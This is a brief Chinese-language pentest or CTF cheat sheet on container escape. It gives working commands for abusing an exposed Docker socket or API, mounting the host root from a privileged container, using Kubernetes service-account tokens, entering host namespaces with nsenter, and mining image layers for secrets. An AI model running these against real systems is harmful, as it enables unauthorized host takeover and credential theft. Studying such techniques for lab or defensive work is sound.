# CD-208 容器与虚拟化：sock / API / 镜像层 / 逃逸面

- **触发条件**
  - 目标有 2375/2376（Docker API）、6443/10250/10255（K8s）、5000（registry）、8080（Harbor）；
  - Web 应用在容器里（`/.dockerenv`、`/proc/1/cgroup`、hostname 像容器 ID）；
  - 拿到 shell，想从容器打到宿主机/其他容器。

- **判据（先看逃逸面，再找凭据）**
  1. 容器内自查：`cat /proc/1/cgroup`、`ls /.dockerenv`、`mount | head`、`capsh --print`、
     `ls /var/run/docker.sock`、`env | grep -i kube`。
  2. **Docker socket 暴露**（最常见）：
     - `docker -H unix:///var/run/docker.sock ps -a`；
     - 起特权容器挂宿主根：`docker run -v /:/host --rm -it alpine chroot /host`；
     - 没有 docker CLI 时用 curl 打 API：`curl --unix-socket /var/run/docker.sock http://x/containers/json`。
  3. **Docker API 远程开放**（2375）：同上，用 `-H tcp://ip:2375`。
  4. **K8s**：service account token（`/var/run/secrets/kubernetes.io/serviceaccount/token`）→
     `kubectl --token=... --server=https://ip:6443 auth can-i --list`；
     有 create pod 权限就挂宿主目录逃逸。
  5. **镜像层挖密钥**：`docker save img -o i.tar && tar -xf i.tar`，在 layer 里搜
     `password/secret/token/id_rsa`。
  6. 经典逃逸面：privileged、`--pid=host` + nsenter、cgroup release_agent、core_pattern、
     /proc/sys/kernel/core_pattern、挂载宿主目录、docker.sock。

- **命令**
  - `curl --unix-socket /var/run/docker.sock http://localhost/version`
  - `docker -H unix:///var/run/docker.sock ps -a`
  - `kubectl --server=https://ip:6443 --token=$TOK --insecure-skip-tls-verify get pods -A`
  - `nsenter -t 1 -m -u -i -n -p sh`（需要 privileged/pid=host）

- **坑**
  - 挂宿主根后记得 `chroot /host`，否则改的是容器；
  - K8s token 默认在 pod 里，先 `auth can-i --list` 再决定打哪；
  - 破坏性操作（删 pod/重启）先确认题目允许，别把靶场弄挂。
